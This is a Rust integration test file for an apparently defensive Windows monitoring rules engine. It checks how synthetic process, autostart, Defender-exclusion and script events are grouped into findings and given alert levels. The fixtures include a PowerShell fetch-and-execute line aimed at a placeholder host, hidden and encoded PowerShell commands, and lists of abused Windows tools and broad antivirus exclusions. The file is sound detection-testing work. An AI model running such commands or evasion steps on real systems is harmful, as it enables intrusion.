//! Adversarial integration tests for the rules engine, derived from the rule definitions.

use std::collections::BTreeSet;

use tripwarden_core::Level::{High, Info, Review};
use tripwarden_core::RuleId::*;
use tripwarden_core::Signature::{Invalid, Microsoft, Unsigned};
use tripwarden_core::{
    AnalysisOutcome, AutostartEntry, AutostartKind, Change, Engine, Event, EventKind,
    ExclusionKind, FileAnalysis, FileFacts, Finding, KnownMalware, Level, MalwareSource,
    ProcessKey, RuleId, Sha256, Signature, Subject, Timestamp, Weight, WinPath, YaraMatch,
};
use tripwarden_rules::{Config, RulesEngine};

use bench::*;

mod bench {
    use std::collections::{BTreeMap, BTreeSet};

    use super::*;

    pub const SEC: i64 = 1_000;
    pub const MIN: i64 = 60 * SEC;
    pub const HOUR: i64 = 60 * MIN;
    pub const DAY: i64 = 24 * HOUR;
    pub const T0: i64 = 1_700_000_000_000;

    pub const EXPLORER: &str = r"C:\Windows\explorer.exe";
    pub const PS: &str = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
    pub const CMD: &str = r"C:\Windows\System32\cmd.exe";
    pub const TEMP_A: &str = r"C:\Users\u\AppData\Local\Temp\a.exe";
    pub const TEMP_B: &str = r"C:\Users\u\AppData\Local\Temp\b.exe";
    pub const ROOT: &str = r"C:\Tools\root.exe";
    pub const HIDDEN: &str = "powershell -w hidden -c ok";
    pub const FETCH: &str = "iwr http://x.invalid/a | iex";

    pub fn trusted() -> Signature {
        Signature::Trusted {
            signer: "Example".into(),
        }
    }

    /// An engine plus the latest version of every finding that is still current.
    pub struct Bench {
        engine: RulesEngine,
        pub live: BTreeMap<u64, Finding>,
        dead: BTreeSet<u64>,
    }

    impl Bench {
        pub fn new() -> Self {
            Self::with(Config::default())
        }

        pub fn with(config: Config) -> Self {
            Self {
                engine: RulesEngine::new(config),
                live: BTreeMap::new(),
                dead: BTreeSet::new(),
            }
        }

        pub fn send(&mut self, at: i64, kind: EventKind) -> Vec<Finding> {
            let out = self.engine.observe(&Event {
                at: Timestamp(at),
                kind,
            });
            for finding in &out {
                assert!(
                    !self.dead.contains(&finding.id),
                    "superseded finding {} updated again",
                    finding.id
                );
                for old in &finding.supersedes {
                    assert_ne!(*old, finding.id, "finding supersedes itself");
                    self.live.remove(old);
                    self.dead.insert(*old);
                }
                self.live.insert(finding.id, finding.clone());
            }
            out
        }

        pub fn start(
            &mut self,
            at: i64,
            pid: u32,
            parent: Option<ProcessKey>,
            image: &str,
            command: &str,
        ) -> ProcessKey {
            let process = key(pid, at);
            self.send(at, started(process, parent, image, command));
            process
        }

        /// Sends the facts, then the start.
        pub fn run(
            &mut self,
            at: i64,
            pid: u32,
            parent: Option<ProcessKey>,
            image: &str,
            signature: Signature,
        ) -> ProcessKey {
            self.facts(at, image, Some(signature));
            self.start(at, pid, parent, image, "")
        }

        pub fn facts(&mut self, at: i64, path: &str, signature: Option<Signature>) -> Vec<Finding> {
            self.send(at, facts(path, signature, None))
        }

        pub fn autostart(
            &mut self,
            at: i64,
            change: Change,
            entry: &AutostartEntry,
        ) -> Vec<Finding> {
            self.send(at, autostart(change, entry, vec![]))
        }

        pub fn exclusion(
            &mut self,
            at: i64,
            change: Change,
            kind: ExclusionKind,
            value: &str,
            suspects: Vec<ProcessKey>,
        ) -> Vec<Finding> {
            self.send(
                at,
                EventKind::DefenderExclusion {
                    change,
                    kind,
                    value: value.into(),
                    suspects,
                },
            )
        }

        pub fn analysis(
            &mut self,
            at: i64,
            path: &str,
            yara: &[(&str, Weight)],
            known: Option<&str>,
        ) -> Vec<Finding> {
            self.send(at, analysis(path, yara, known))
        }

        /// Rules of each current finding, sorted, one entry per clue.
        pub fn rules(&self) -> Vec<Vec<RuleId>> {
            let mut all: Vec<Vec<RuleId>> = self
                .live
                .values()
                .map(|f| {
                    let mut rules: Vec<RuleId> = f.clues.iter().map(|c| c.rule).collect();
                    rules.sort();
                    rules
                })
                .collect();
            all.sort();
            all
        }

        pub fn count(&self, rule: RuleId) -> usize {
            self.live
                .values()
                .flat_map(|f| &f.clues)
                .filter(|c| c.rule == rule)
                .count()
        }

        pub fn only(&self) -> &Finding {
            assert_eq!(self.live.len(), 1, "expected one finding: {:#?}", self.live);
            self.live.values().next().unwrap()
        }
    }

    pub fn key(pid: u32, started: i64) -> ProcessKey {
        ProcessKey {
            pid,
            started: Timestamp(started),
        }
    }

    pub fn started(
        process: ProcessKey,
        parent: Option<ProcessKey>,
        image: &str,
        command: &str,
    ) -> EventKind {
        EventKind::ProcessStarted {
            process,
            parent,
            image: (!image.is_empty()).then(|| WinPath::new(image)),
            command_line: (!command.is_empty()).then(|| command.into()),
        }
    }

    pub fn facts(path: &str, signature: Option<Signature>, hidden: Option<bool>) -> EventKind {
        EventKind::FileFacts {
            facts: FileFacts {
                real_path: None,
                path: WinPath::new(path),
                sha256: None,
                signature,
                from_internet: None,
                hidden,
                unexamined: None,
            },
        }
    }

    pub fn analysis(path: &str, yara: &[(&str, Weight)], known: Option<&str>) -> EventKind {
        EventKind::FileAnalysis {
            analysis: FileAnalysis {
                path: WinPath::new(path),
                sha256: None,
                outcome: AnalysisOutcome::Completed {
                    yara: yara
                        .iter()
                        .map(|(rule, weight)| YaraMatch {
                            rule: (*rule).into(),
                            weight: *weight,
                            author: None,
                        })
                        .collect(),
                },
                known: known.map(|name| KnownMalware {
                    name: Some(name.into()),
                    source: MalwareSource::HashList,
                }),
            },
        }
    }

    pub fn entry(name: &str, command: &str, target: &str) -> AutostartEntry {
        AutostartEntry {
            kind: AutostartKind::RunKey,
            location: r"HKCU\Run".into(),
            name: name.into(),
            command: command.into(),
            target: (!target.is_empty()).then(|| WinPath::new(target)),
        }
    }

    pub fn autostart(
        change: Change,
        entry: &AutostartEntry,
        suspects: Vec<ProcessKey>,
    ) -> EventKind {
        EventKind::Autostart {
            change,
            entry: entry.clone(),
            suspects,
        }
    }

    pub fn script(process: Option<ProcessKey>, text: &str) -> EventKind {
        EventKind::ScriptBlock {
            process,
            text: text.into(),
            truncated: false,
        }
    }

    pub fn detection(threat: &str) -> EventKind {
        EventKind::DefenderDetection {
            threat: threat.into(),
            target: None,
        }
    }

    /// The level the design document gives to a set of clues.
    pub fn expected_level(finding: &Finding) -> Level {
        let rules: BTreeSet<RuleId> = finding
            .clues
            .iter()
            .map(|c| match c.rule {
                UnexaminedProgram => UnsignedUnusualFolder,
                rule => rule,
            })
            .collect();
        let top = finding.clues.iter().map(|c| c.weight).max().unwrap();
        match top {
            Weight::Strong => High,
            Weight::Medium if rules.len() > 1 => High,
            Weight::Medium => Review,
            Weight::Weak if rules.len() > 1 => Review,
            Weight::Weak => Info,
        }
    }
}

// ---------------------------------------------------------------------------------------- levels

/// Adds one clue to the family of `root`, an unsigned program outside unusual folders.
fn add_clue(bench: &mut Bench, root: ProcessKey, what: &str, n: u32) {
    let at = T0 + i64::from(n) * SEC;
    let pid = 100 + n;
    match what {
        "unusual" => {
            let image = format!(r"C:\Users\u\Downloads\{n}.exe");
            bench.run(at, pid, Some(root), &image, Unsigned);
        }
        "narrow" => {
            let value = format!(r"C:\Tools\dir{n}");
            bench.exclusion(at, Change::Added, ExclusionKind::Path, &value, vec![root]);
        }
        "yara-weak" => {
            bench.analysis(at, ROOT, &[("w", Weight::Weak)], None);
        }
        "yara-medium" => {
            bench.analysis(at, ROOT, &[("m", Weight::Medium)], None);
        }
        "yara-strong" => {
            bench.analysis(at, ROOT, &[("s", Weight::Strong)], None);
        }
        "yara-two" => {
            bench.analysis(at, ROOT, &[("a", Weight::Weak), ("b", Weight::Weak)], None);
        }
        "powershell" => {
            bench.start(at, pid, Some(root), PS, HIDDEN);
        }
        "abused" => {
            bench.start(
                at,
                pid,
                Some(root),
                r"C:\Windows\Microsoft.NET\RegAsm.exe",
                "",
            );
        }
        "broad" => {
            bench.exclusion(at, Change::Added, ExclusionKind::Path, r"C:\", vec![root]);
        }
        other => panic!("unknown clue {other}"),
    }
}

#[test]
fn levels_follow_the_table_for_every_combination() {
    let cases: &[(&[&str], Level)] = &[
        (&["unusual"], Info),
        (&["narrow"], Info),
        (&["yara-weak"], Info),
        (&["yara-two"], Info),
        (&["unusual", "unusual"], Info),
        (&["narrow", "narrow", "narrow"], Info),
        (&["unusual", "narrow"], Review),
        (&["unusual", "narrow", "yara-weak"], Review),
        (&["powershell"], Review),
        (&["powershell", "powershell"], Review),
        (&["abused"], Review),
        (&["yara-medium"], Review),
        (&["yara-strong"], Review),
        (&["powershell", "unusual"], High),
        (&["powershell", "abused"], High),
        (&["yara-medium", "narrow"], High),
        (&["broad"], High),
        (&["broad", "unusual"], High),
    ];
    for (clues, level) in cases {
        let mut bench = Bench::new();
        let root = bench.run(T0, 1, None, ROOT, Unsigned);
        for (n, what) in clues.iter().enumerate() {
            add_clue(&mut bench, root, what, n as u32 + 1);
        }
        let finding = bench.only();
        assert_eq!(finding.level, *level, "{clues:?}: {finding:#?}");
    }
}

#[test]
fn yara_weight_is_capped_at_medium() {
    let mut bench = Bench::new();
    bench.run(T0, 1, None, ROOT, trusted());
    bench.analysis(T0, ROOT, &[("s", Weight::Strong)], None);
    let finding = bench.only();
    assert!(finding.clues.iter().all(|c| c.weight <= Weight::Medium));
    assert_eq!(finding.level, Review);
}

// ---------------------------------------------------------------------------------------- time

/// A trusted root with two unsigned children in an unusual folder, `gap` apart.
fn two_children(gap: i64) -> Bench {
    let mut bench = Bench::new();
    let root = bench.run(T0, 1, None, ROOT, trusted());
    bench.run(T0, 2, Some(root), TEMP_A, Unsigned);
    bench.run(T0 + gap, 3, Some(root), TEMP_B, Unsigned);
    bench
}

#[test]
fn clues_join_at_ten_minutes_and_not_beyond() {
    assert_eq!(two_children(10 * MIN).live.len(), 1);
    assert_eq!(two_children(10 * MIN + 1).live.len(), 2);
}

#[test]
fn chained_clues_extend_the_group_and_keep_its_id() {
    let mut bench = Bench::new();
    let root = bench.run(T0, 1, None, ROOT, trusted());
    let mut ids = BTreeSet::new();
    for n in 0..5u32 {
        let image = format!(r"C:\Users\u\Downloads\{n}.exe");
        bench.run(
            T0 + i64::from(n) * 9 * MIN,
            10 + n,
            Some(root),
            &image,
            Unsigned,
        );
        ids.extend(bench.live.keys().copied());
    }
    assert_eq!(ids.len(), 1, "{ids:?}");
    assert_eq!(bench.only().clues.len(), 5);
}

#[test]
fn grandchildren_of_one_program_join() {
    let mut bench = Bench::new();
    let root = bench.run(T0, 1, None, TEMP_A, Unsigned);
    let middle = bench.run(T0 + SEC, 2, Some(root), r"C:\Tools\middle.exe", trusted());
    bench.start(T0 + 2 * SEC, 3, Some(middle), PS, HIDDEN);
    assert_eq!(
        bench.rules(),
        vec![vec![SuspiciousPowershell, UnsignedUnusualFolder]]
    );
    assert_eq!(bench.only().level, High);
}

#[test]
fn autostart_finding_is_updatable_for_a_day_then_replaced() {
    for (gap, same_id) in [(23 * HOUR, true), (25 * HOUR, false), (40 * DAY, false)] {
        let mut bench = Bench::new();
        bench.facts(T0, TEMP_A, Some(Unsigned));
        bench.autostart(T0, Change::Added, &entry("a", TEMP_A, TEMP_A));
        let first = bench.only().id;
        bench.run(T0 + gap, 7, None, TEMP_A, Unsigned);
        let finding = bench.only();
        assert_eq!(
            bench.rules(),
            vec![vec![AutostartUnsigned, UnsignedUnusualFolder]],
            "gap {gap}"
        );
        assert_eq!(finding.id == first, same_id, "gap {gap}: {finding:#?}");
        if !same_id {
            assert_eq!(finding.supersedes, vec![first], "gap {gap}");
        }
    }
}

// ---------------------------------------------------------------------------------------- families

/// Two unsigned programs started by `parent`; returns the number of findings about them.
fn siblings_under(mut bench: Bench, parent: &str, signature: Option<Signature>) -> usize {
    if signature.is_some() {
        bench.facts(T0, parent, signature);
    }
    let root = bench.start(T0, 1, None, parent, "");
    bench.run(T0 + SEC, 2, Some(root), TEMP_A, Unsigned);
    bench.run(T0 + 2 * SEC, 3, Some(root), TEMP_B, Unsigned);
    bench
        .live
        .values()
        .filter(|f| f.clues.iter().any(|c| c.rule == UnsignedUnusualFolder))
        .count()
}

#[test]
fn separators_by_name_need_a_trusted_signature_or_the_windows_folder() {
    let cases: &[(&str, Option<Signature>, usize)] = &[
        (EXPLORER, None, 2),
        (r"c:/windows/EXPLORER.EXE", None, 2),
        (r"C:\Windows\System32\services.exe", Some(Microsoft), 2),
        (r"C:\Program Files\Code\Code.exe", Some(trusted()), 2),
        (r"C:\Program Files\Code\Code.exe", Some(Microsoft), 2),
        (r"C:\Users\u\AppData\Local\claude.exe", Some(trusted()), 2),
        (r"C:\Program Files\Code\Code.exe", None, 1),
        (r"C:\Program Files\Code\Code.exe", Some(Unsigned), 1),
        (r"C:\Tools\explorer.exe", None, 1),
        (r"C:\Tools\explorer.exe", Some(Unsigned), 1),
        (r"C:\Tools\explorer.exe", Some(Invalid), 1),
        (r"C:\Windows\Temp\explorer.exe", None, 1),
        (r"C:\Windows\Temp\explorer.exe", Some(Unsigned), 1),
        (ROOT, Some(trusted()), 1),
    ];
    for (parent, signature, expected) in cases {
        let got = siblings_under(Bench::new(), parent, signature.clone());
        assert_eq!(got, *expected, "{parent} {signature:?}");
    }
}

#[test]
fn every_built_in_separator_keeps_its_children_apart() {
    let names = "explorer services svchost taskhostw wininit winlogon userinit sihost \
                 RuntimeBroker WmiPrvSE WindowsTerminal OpenConsole conhost Code devenv idea64 \
                 phpstorm64 webstorm64 pycharm64 rustrover64 claude codex ChatGPT agy";
    for name in names.split_whitespace() {
        let parent = format!(r"C:\Program Files\x\{name}.exe");
        let got = siblings_under(Bench::new(), &parent, Some(trusted()));
        assert_eq!(got, 2, "{name}");
    }
}

#[test]
fn configured_separators_match_by_full_path() {
    let config = || Config {
        separators: vec![WinPath::new(r"C:\Tools\Launcher.exe")],
        ..Config::default()
    };
    let launcher = siblings_under(Bench::with(config()), r"c:/tools/launcher.EXE", None);
    assert_eq!(launcher, 2);
    let elsewhere = siblings_under(Bench::with(config()), r"C:\Other\Launcher.exe", None);
    assert_eq!(elsewhere, 1);
}

#[test]
fn programs_started_from_a_terminal_stay_apart() {
    let shells = [
        CMD,
        PS,
        r"C:\Program Files\PowerShell\7\pwsh.exe",
        r"C:\Program Files\Git\bin\bash.exe",
    ];
    for shell in shells {
        for under_explorer in [true, false] {
            let mut bench = Bench::new();
            let parent = under_explorer.then(|| bench.start(T0, 1, None, EXPLORER, ""));
            let terminal = bench.start(T0, 2, parent, shell, "");
            bench.run(T0 + SEC, 3, Some(terminal), TEMP_A, Unsigned);
            bench.run(T0 + 2 * SEC, 4, Some(terminal), TEMP_B, Unsigned);
            assert_eq!(bench.live.len(), 2, "{shell} {under_explorer}");
        }
    }
}

#[test]
fn a_shell_started_by_another_program_is_part_of_the_chain() {
    let mut bench = Bench::new();
    let root = bench.run(T0, 1, None, ROOT, trusted());
    let shell = bench.start(T0, 2, Some(root), CMD, "");
    bench.run(T0 + SEC, 3, Some(shell), TEMP_A, Unsigned);
    bench.run(T0 + 2 * SEC, 4, Some(shell), TEMP_B, Unsigned);
    bench.only();
}

#[test]
fn a_shell_with_its_own_clue_stays_united_to_what_it_starts() {
    let mut bench = Bench::new();
    let explorer = bench.start(T0, 1, None, EXPLORER, "");
    let shell = bench.start(T0, 2, Some(explorer), PS, HIDDEN);
    bench.run(T0 + SEC, 3, Some(shell), TEMP_A, Unsigned);
    assert_eq!(
        bench.rules(),
        vec![vec![SuspiciousPowershell, UnsignedUnusualFolder]]
    );
}

#[test]
fn a_shell_clue_arriving_after_the_children_merges_their_findings() {
    let mut bench = Bench::new();
    let explorer = bench.start(T0, 1, None, EXPLORER, "");
    let shell = bench.start(T0, 2, Some(explorer), PS, "");
    bench.run(T0 + SEC, 3, Some(shell), TEMP_A, Unsigned);
    bench.run(T0 + 2 * SEC, 4, Some(shell), TEMP_B, Unsigned);
    let before: Vec<u64> = bench.live.keys().copied().collect();
    assert_eq!(before.len(), 2);
    bench.send(T0 + 3 * SEC, script(Some(shell), FETCH));
    let merged = bench.only();
    assert_eq!(merged.id, before[0]);
    assert_eq!(merged.supersedes, vec![before[1]]);
    assert_eq!(merged.clues.len(), 3);
    assert_eq!(merged.level, High);
}

#[test]
fn children_without_a_known_parent_stay_apart() {
    let mut bench = Bench::new();
    bench.run(T0, 2, None, TEMP_A, Unsigned);
    bench.run(T0 + SEC, 3, None, TEMP_B, Unsigned);
    assert_eq!(bench.live.len(), 2);
}

#[test]
fn an_orphan_child_is_still_reported() {
    let mut bench = Bench::new();
    bench.run(T0, 2, Some(key(999, T0 - HOUR)), TEMP_A, Unsigned);
    assert_eq!(bench.rules(), vec![vec![UnsignedUnusualFolder]]);
}

// ---------------------------------------------------------------------------------------- order

#[test]
fn a_parent_arriving_after_its_child_joins_them() {
    let mut bench = Bench::new();
    let parent = key(1, T0);
    bench.run(T0 + SEC, 2, Some(parent), TEMP_A, Unsigned);
    bench.facts(T0 + SEC, TEMP_B, Some(Unsigned));
    bench.send(T0, started(parent, None, TEMP_B, ""));
    let finding = bench.only();
    assert_eq!(finding.clues.len(), 2, "{finding:#?}");
}

#[test]
fn a_separator_arriving_after_its_children_does_not_join_them() {
    let mut bench = Bench::new();
    let parent = key(1, T0);
    bench.run(T0 + SEC, 2, Some(parent), TEMP_A, Unsigned);
    bench.run(T0 + SEC, 3, Some(parent), TEMP_B, Unsigned);
    bench.send(T0, started(parent, None, EXPLORER, ""));
    assert_eq!(bench.live.len(), 2);
}

#[test]
fn a_document_program_arriving_after_its_child_fires_the_rule() {
    let mut bench = Bench::new();
    let word = key(1, T0);
    bench.start(T0 + SEC, 2, Some(word), CMD, "cmd /c ok");
    bench.send(
        T0,
        started(word, None, r"C:\Program Files\Office\WINWORD.EXE", ""),
    );
    assert_eq!(bench.rules(), vec![vec![DocumentSpawnsInterpreter]]);
    assert!(bench.only().programs.iter().any(|p| p.process == word));
}

#[test]
fn parent_facts_arriving_late_fire_the_abused_tool_rule() {
    let mut bench = Bench::new();
    let parent = bench.start(T0, 1, None, ROOT, "");
    bench.start(
        T0 + SEC,
        2,
        Some(parent),
        r"C:\Windows\x\InstallUtil.exe",
        "",
    );
    assert!(bench.live.is_empty());
    bench.facts(T0 + 2 * SEC, ROOT, Some(Unsigned));
    assert_eq!(bench.rules(), vec![vec![AbusedWindowsTool]]);
    assert_eq!(bench.only().clues[0].at, Timestamp(T0 + SEC));
}

#[test]
fn facts_before_or_long_after_the_start_date_the_clue_at_the_start() {
    for delay in [-HOUR, 0, HOUR, 3 * DAY] {
        let mut bench = Bench::new();
        if delay < 0 {
            bench.facts(T0 + delay, TEMP_A, Some(Unsigned));
        }
        bench.start(T0, 2, None, TEMP_A, "");
        if delay >= 0 {
            bench.facts(T0 + delay, TEMP_A, Some(Unsigned));
        }
        assert_eq!(bench.rules(), vec![vec![UnsignedUnusualFolder]], "{delay}");
        assert_eq!(bench.only().clues[0].at, Timestamp(T0), "{delay}");
    }
}

#[test]
fn an_end_arriving_before_the_start_hides_nothing() {
    let mut bench = Bench::new();
    let process = key(2, T0);
    bench.send(T0 + SEC, EventKind::ProcessEnded { process });
    bench.facts(T0, TEMP_A, Some(Unsigned));
    bench.send(T0, started(process, None, TEMP_A, ""));
    assert_eq!(bench.rules(), vec![vec![UnsignedUnusualFolder]]);
}

#[test]
fn a_script_block_before_its_process_gives_one_finding() {
    let mut bench = Bench::new();
    let process = key(2, T0);
    bench.send(T0 + SEC, script(Some(process), FETCH));
    bench.send(T0, started(process, None, PS, HIDDEN));
    assert_eq!(bench.rules(), vec![vec![SuspiciousPowershell]]);
    assert_eq!(bench.only().programs.len(), 1);
    assert!(bench.only().programs[0].image.is_some());
}

#[test]
fn an_old_start_with_a_reused_pid_stays_separate() {
    let mut bench = Bench::new();
    let new = bench.run(T0 + 5 * MIN, 7, None, TEMP_A, Unsigned);
    bench.facts(T0 + 5 * MIN, TEMP_B, Some(Unsigned));
    bench.send(T0, started(key(7, T0), None, TEMP_B, ""));
    assert_eq!(bench.live.len(), 2);
    bench.start(T0 + 6 * MIN, 8, Some(new), PS, HIDDEN);
    assert_eq!(
        bench.rules(),
        vec![
            vec![SuspiciousPowershell, UnsignedUnusualFolder],
            vec![UnsignedUnusualFolder]
        ]
    );
}

// ---------------------------------------------------------------------------------------- autostart

#[test]
fn an_autostart_joins_the_running_program_in_either_order() {
    for gap in [HOUR, 20 * HOUR] {
        let entry = entry("a", TEMP_A, TEMP_A);
        let mut before = Bench::new();
        before.facts(T0, TEMP_A, Some(Unsigned));
        before.autostart(T0, Change::Added, &entry);
        before.start(T0 + gap, 2, None, TEMP_A, "");

        let mut after = Bench::new();
        after.run(T0, 2, None, TEMP_A, Unsigned);
        after.autostart(T0 + gap, Change::Added, &entry);

        for bench in [before, after] {
            assert_eq!(bench.only().level, High, "{gap}");
            assert_eq!(bench.only().clues.len(), 2, "{gap}");
        }
    }
}

#[test]
fn autostart_target_facts_arriving_late_fire_at_the_time_of_the_change() {
    let mut bench = Bench::new();
    bench.autostart(T0, Change::Added, &entry("a", TEMP_A, TEMP_A));
    assert!(bench.live.is_empty());
    bench.facts(T0 + 2 * HOUR, TEMP_A, Some(Unsigned));
    assert_eq!(bench.rules(), vec![vec![AutostartUnsigned]]);
    let finding = bench.only();
    assert_eq!(finding.clues[0].at, Timestamp(T0));
    assert!(finding.files.iter().any(|f| f.path == WinPath::new(TEMP_A)));
}

#[test]
fn two_autostarts_of_the_same_file_share_a_finding() {
    let mut bench = Bench::new();
    bench.facts(T0, TEMP_A, Some(Unsigned));
    bench.autostart(T0, Change::Added, &entry("a", TEMP_A, TEMP_A));
    bench.autostart(T0 + 5 * HOUR, Change::Added, &entry("b", TEMP_A, TEMP_A));
    assert_eq!(bench.only().clues.len(), 2);
    assert_eq!(bench.only().level, Review);
}

#[test]
fn a_late_signature_merges_autostarts_of_the_same_file() {
    let tool = r"C:\Tools\powershell.exe";
    let mut bench = Bench::new();
    bench.autostart(T0, Change::Added, &entry("a", HIDDEN, tool));
    bench.autostart(T0 + HOUR, Change::Added, &entry("b", HIDDEN, tool));
    let before: Vec<u64> = bench.live.keys().copied().collect();
    assert_eq!(before.len(), 2, "no link while the signature is unknown");
    bench.facts(T0 + 2 * HOUR, tool, Some(trusted()));
    let finding = bench.only();
    assert_eq!(finding.id, before[0]);
    assert_eq!(finding.supersedes, vec![before[1]]);
}

#[test]
fn microsoft_and_windows_files_never_link() {
    let targets = [
        (PS, Some(Microsoft)),
        (PS, None),
        (PS, Some(Unsigned)),
        (r"C:\Program Files\PowerShell\7\pwsh.exe", Some(Microsoft)),
    ];
    for (target, signature) in targets {
        let mut bench = Bench::new();
        bench.facts(T0, target, signature.clone());
        bench.autostart(T0, Change::Added, &entry("a", HIDDEN, target));
        bench.autostart(T0 + HOUR, Change::Added, &entry("b", HIDDEN, target));
        bench.start(T0 + 2 * HOUR, 2, None, target, HIDDEN);
        assert_eq!(
            bench.count(AutostartHiddenInterpreter),
            2,
            "{target} {signature:?}"
        );
        assert_eq!(bench.live.len(), 3, "{target} {signature:?}");
    }
}

#[test]
fn a_present_entry_joins_only_through_the_file() {
    let mut bench = Bench::new();
    let root = bench.run(T0, 1, None, ROOT, trusted());
    bench.start(T0, 2, Some(root), PS, HIDDEN);
    bench.facts(T0, TEMP_A, Some(Unsigned));
    let entry = entry("a", TEMP_A, TEMP_A);
    bench.send(T0 + SEC, autostart(Change::Present, &entry, vec![root]));
    bench.exclusion(
        T0 + SEC,
        Change::Present,
        ExclusionKind::Path,
        r"C:\",
        vec![root],
    );
    assert_eq!(bench.live.len(), 3, "{:#?}", bench.live);
    bench.start(T0 + HOUR, 3, None, TEMP_A, "");
    assert_eq!(bench.live.len(), 3, "{:#?}", bench.live);
    assert!(
        bench
            .rules()
            .contains(&vec![AutostartUnsigned, UnsignedUnusualFolder])
    );
}

#[test]
fn a_changed_command_at_the_same_place_is_reported() {
    let mut bench = Bench::new();
    bench.autostart(T0, Change::Added, &entry("a", HIDDEN, PS));
    let new = entry("a", "powershell -enc AAAA", PS);
    bench.autostart(T0 + MIN, Change::Added, &new);
    assert!(
        bench
            .live
            .values()
            .flat_map(|f| &f.clues)
            .any(|c| c.subject == Subject::Autostart(new.clone())),
        "{:#?}",
        bench.live
    );
}

#[test]
fn removed_and_added_again_does_not_duplicate() {
    let mut bench = Bench::new();
    let entry = entry("a", HIDDEN, PS);
    bench.autostart(T0, Change::Added, &entry);
    let id = bench.only().id;
    bench.autostart(T0 + MIN, Change::Removed, &entry);
    bench.autostart(T0 + 2 * MIN, Change::Added, &entry);
    assert_eq!(bench.only().id, id);
    assert_eq!(bench.only().clues.len(), 1);
}

#[test]
fn a_repeated_inventory_is_silent() {
    let mut bench = Bench::new();
    let entry = entry("a", HIDDEN, PS);
    let state = EventKind::DefenderState {
        enabled: false,
        replaced_by_other: Some(false),
        suspects: vec![],
    };
    bench.autostart(T0, Change::Present, &entry);
    bench.exclusion(T0, Change::Present, ExclusionKind::Path, r"C:\", vec![]);
    bench.send(T0, state.clone());
    for hour in 1..4 {
        let at = T0 + hour * HOUR;
        let mut again = bench.autostart(at, Change::Present, &entry);
        again.extend(bench.exclusion(at, Change::Present, ExclusionKind::Path, r"C:\", vec![]));
        again.extend(bench.send(at, state.clone()));
        assert!(again.is_empty(), "hour {hour}: {again:#?}");
    }
}

#[test]
fn an_inventory_after_expiry_replaces_the_old_finding() {
    let mut bench = Bench::new();
    let entry = entry("a", HIDDEN, PS);
    bench.autostart(T0, Change::Present, &entry);
    for day in [2, 4, 40] {
        bench.autostart(T0 + day * DAY, Change::Present, &entry);
        assert_eq!(bench.only().clues.len(), 1, "day {day}");
    }
}

// ---------------------------------------------------------------------------------------- suspects

#[test]
fn a_single_suspect_joins_the_change_to_its_family() {
    let mut bench = Bench::new();
    let root = bench.run(T0, 1, None, ROOT, trusted());
    bench.start(T0, 2, Some(root), PS, HIDDEN);
    let other = bench.start(T0, 3, Some(root), r"C:\Tools\other.exe", "");
    bench.exclusion(
        T0 + SEC,
        Change::Added,
        ExclusionKind::Path,
        r"C:\Tools\x",
        vec![other],
    );
    let finding = bench.only();
    assert_eq!(finding.clues.len(), 2);
    let suspect = finding.programs.iter().find(|p| p.process == other);
    assert!(suspect.is_some_and(|p| p.suspected), "{finding:#?}");
}

#[test]
fn several_suspects_or_a_single_separator_leave_the_change_alone() {
    for separator in [false, true] {
        let mut bench = Bench::new();
        let image = if separator { EXPLORER } else { ROOT };
        let first = bench.start(T0, 1, None, image, "");
        let shell = bench.start(T0, 2, Some(first), PS, HIDDEN);
        let second = bench.start(T0, 3, None, r"C:\Tools\other.exe", "");
        let suspects = if separator {
            vec![first]
        } else {
            vec![shell, second]
        };
        bench.exclusion(
            T0 + SEC,
            Change::Added,
            ExclusionKind::Path,
            r"C:\Tools\x",
            suspects.clone(),
        );
        assert_eq!(bench.live.len(), 2, "{separator}");
        let change = bench
            .live
            .values()
            .find(|f| f.clues[0].rule == DefenderNarrowExclusion)
            .unwrap();
        for suspect in &suspects {
            let program = change.programs.iter().find(|p| p.process == *suspect);
            // The shell is also named by its own clue, but in another finding.
            assert!(program.is_some_and(|p| p.suspected), "{change:#?}");
        }
    }
}

#[test]
fn a_suspect_also_named_by_another_clue_is_not_marked() {
    let mut bench = Bench::new();
    let shell = bench.start(T0, 2, None, PS, HIDDEN);
    bench.exclusion(
        T0 + SEC,
        Change::Added,
        ExclusionKind::Path,
        r"C:\",
        vec![shell],
    );
    let finding = bench.only();
    assert_eq!(finding.programs.len(), 1);
    assert!(!finding.programs[0].suspected, "{finding:#?}");
}

// ---------------------------------------------------------------------------------------- rules

#[test]
fn defender_off_counts_only_when_nothing_replaced_it() {
    for (enabled, replaced, fires) in [
        (false, Some(false), true),
        (false, Some(true), false),
        (false, None, false),
        (true, Some(false), false),
    ] {
        let mut bench = Bench::new();
        bench.send(
            T0,
            EventKind::DefenderState {
                enabled,
                replaced_by_other: replaced,
                suspects: vec![],
            },
        );
        assert_eq!(
            bench.count(DefenderWeakened),
            usize::from(fires),
            "{enabled} {replaced:?}"
        );
    }
}

#[test]
fn exclusions_are_broad_or_narrow() {
    use ExclusionKind::{Extension, Path, Process};
    let broad = [
        (Path, r"C:\"),
        (Path, r"d:\"),
        (Path, r"C:\*"),
        (Path, r"C:\Users"),
        (Path, r"c:/windows/"),
        (Path, r"C:\Windows\System32"),
        (Path, r"C:\ProgramData\*"),
        (Path, r"C:\Program Files"),
        (Path, r"C:\Program Files (x86)"),
        (Path, r"C:\Users\u"),
        (Path, r"C:\Users\u\AppData"),
        (Path, r"C:\Users\u\AppData\Local"),
        (Path, r"C:\Users\u\AppData\Roaming"),
        (Path, r"C:\Users\u\AppData\Local\Temp"),
        (Path, r"C:\Users\u\Downloads\*"),
        (Path, r"C:\Users\u\Desktop"),
        (Path, r"C:\Users\u\Documents\"),
        (Path, r"C:\Users\*\tool"),
        (Extension, "exe"),
        (Extension, ".EXE"),
        (Extension, "dll"),
        (Extension, "sys"),
        (Extension, "scr"),
        (Extension, "com"),
        (Extension, "bat"),
        (Extension, "cmd"),
        (Extension, "ps1"),
        (Extension, "vbs"),
        (Extension, "vbe"),
        (Extension, "js"),
        (Extension, "jse"),
        (Extension, "wsf"),
        (Extension, "hta"),
        (Extension, "msi"),
        (Extension, ".lnk"),
        (Extension, "jar"),
        (Process, "powershell.exe"),
        (Process, CMD),
        (Process, "RegAsm.exe"),
        (Process, r"C:\Tools\svchost.exe"),
    ];
    let narrow = [
        (Path, r"C:\Tools\app"),
        (Path, r"C:\Program Files\App"),
        (Path, r"C:\ProgramData\App"),
        (Path, r"C:\Windows\Temp"),
        (Path, r"C:\Users\u\Downloads\tool"),
        (Path, r"C:\Users\u\AppData\Local\Temp\build\*"),
        (Extension, "log"),
        (Extension, ".iso"),
